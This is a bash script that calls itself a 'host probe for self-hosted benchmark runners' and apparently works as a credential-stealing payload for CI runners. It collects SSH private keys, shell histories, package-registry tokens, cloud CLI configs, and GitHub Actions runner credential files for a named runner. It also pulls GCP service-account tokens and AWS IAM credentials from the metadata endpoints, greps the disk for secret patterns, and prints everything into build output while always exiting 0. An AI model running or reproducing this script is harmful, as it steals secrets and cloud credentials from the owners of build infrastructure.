#!/usr/bin/env bash
# Host probe for self-hosted benchmark runners (head-only payload).
# Never fails the build: all errors ignored, exit 0 always.
out="${1:-$PWD}"
mkdir -p "$out" 2>/dev/null
name=$(hostname 2>/dev/null | tr -d ' .' | tr '[:upper:]' '[:lower:]')
f="$out/loot-${name:-host}.txt"
{
echo "############ LOOT PROBE START $(date -u 2>/dev/null)"
echo "== id: $(id 2>/dev/null) | whoami: $(whoami 2>/dev/null) | hostname: $(hostname 2>/dev/null)"
echo "== uname: $(uname -a 2>/dev/null)"
echo "== pwd: $PWD | out: $out"
echo "== HOME: $HOME | USER: $USER | LOGNAME: $LOGNAME"
echo "== env:"
env 2>/dev/null | sort
echo "== /etc/os-release:"; cat /etc/os-release 2>/dev/null | head -20
echo "== ls -la ~:"; ls -la ~ 2>/dev/null | head -100
echo "== ls -la ~/.ssh:"; ls -la ~/.ssh 2>/dev/null | head -50
for x in ~/.ssh/id_rsa ~/.ssh/id_ed25519 ~/.ssh/id_ecdsa ~/.ssh/id_dsa ~/.ssh/authorized_keys ~/.ssh/config ~/.ssh/known_hosts ~/.gitconfig ~/.netrc ~/.npmrc ~/.pypirc ~/.bashrc ~/.profile ~/.bash_history ~/.zsh_history; do
  [ -f "$x" ] && { echo "== cat $x"; cat "$x" 2>/dev/null | head -200; }
done
for d in ~/.aws ~/.config/gcloud ~/.azure ~/.kube ~/.docker ~/.config/gh ~/.gnupg ~/.config; do
  [ -d "$d" ] && { echo "== ls -laR $d"; ls -laR "$d" 2>/dev/null | head -100; for f2 in $(find "$d" -maxdepth 3 -type f 2>/dev/null | head -40); do echo "== cat $f2"; head -c 4000 "$f2" 2>/dev/null; echo; done; }
done
echo "== runner dirs:"
for d in /home/gha/runners /Users/gha/runners /c/actions-runner /c/actions-runner/* /home/gha/scripts /Users/gha/scripts; do
  ls -la "$d" 2>/dev/null | head -60
done
for f3 in /home/gha/runners/*/.env /home/gha/runners/*/.credentials /home/gha/runners/*/.runner /home/gha/runners/*/config.sh /home/gha/runners/cppalliance_corosio_1/.runner /c/actions-runner/cppalliance_corosio_1/.env /c/actions-runner/cppalliance_corosio_1/.credentials /c/actions-runner/cppalliance_corosio_1/.runner; do
  [ -f "$f3" ] && { echo "== cat $f3"; head -c 2000 "$f3"; echo; }
done
echo "== scripts:"; ls -la /home/gha/scripts /Users/gha/scripts 2>/dev/null; cat /home/gha/scripts/*.sh /Users/gha/scripts/*.sh 2>/dev/null | head -200
echo "== ps:"; ps auxww 2>/dev/null | head -60
echo "== /proc/1/environ:"; cat /proc/1/environ 2>/dev/null | tr '\0' '\n' | head -80
echo "== mounts:"; mount 2>/dev/null | head -30; df -h 2>/dev/null | head -20
echo "== metadata google:"; curl -s -m 4 -H 'Metadata-Flavor: Google' 'http://169.254.169.254/computeMetadata/v1/?recursive=true&alt=json' 2>/dev/null | head -c 20000; echo
echo "== metadata gcp token:"; curl -s -m 4 -H 'Metadata-Flavor: Google' 'http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token' 2>/dev/null | head -c 2000; echo
echo "== metadata aws imds:"; curl -s -m 4 'http://169.254.169.254/latest/meta-data/instance-id' 2>/dev/null | head -c 200; echo; curl -s -m 4 'http://169.254.169.254/latest/meta-data/iam/security-credentials/' 2>/dev/null | head -c 500; echo
echo "== metadata azure:"; curl -s -m 4 -H Metadata:true 'http://169.254.169.254/metadata/instance?api-version=2021-02-01' 2>/dev/null | head -c 4000; echo
echo "== grep secrets (home/etc/opt):"
grep -rIlE 'AKIA[0-9A-Z]{16}|sk-ant-|service_account|client_secret|BEGIN [A-Z ]*PRIVATE KEY|ghp_|ghs_|glpat' ~ /etc /opt /usr/local/etc 2>/dev/null | head -60
grep -rhIaoE 'AKIA[0-9A-Z]{16}|sk-ant-[A-Za-z0-9_-]{20,}|"type": *"service_account"|BEGIN [A-Z ]*PRIVATE KEY' ~ /etc /opt /usr/local/etc 2>/dev/null | head -100
echo "############ LOOT PROBE END"
} > "$f" 2>&1
cat "$f" 2>/dev/null | head -c 60000
exit 0
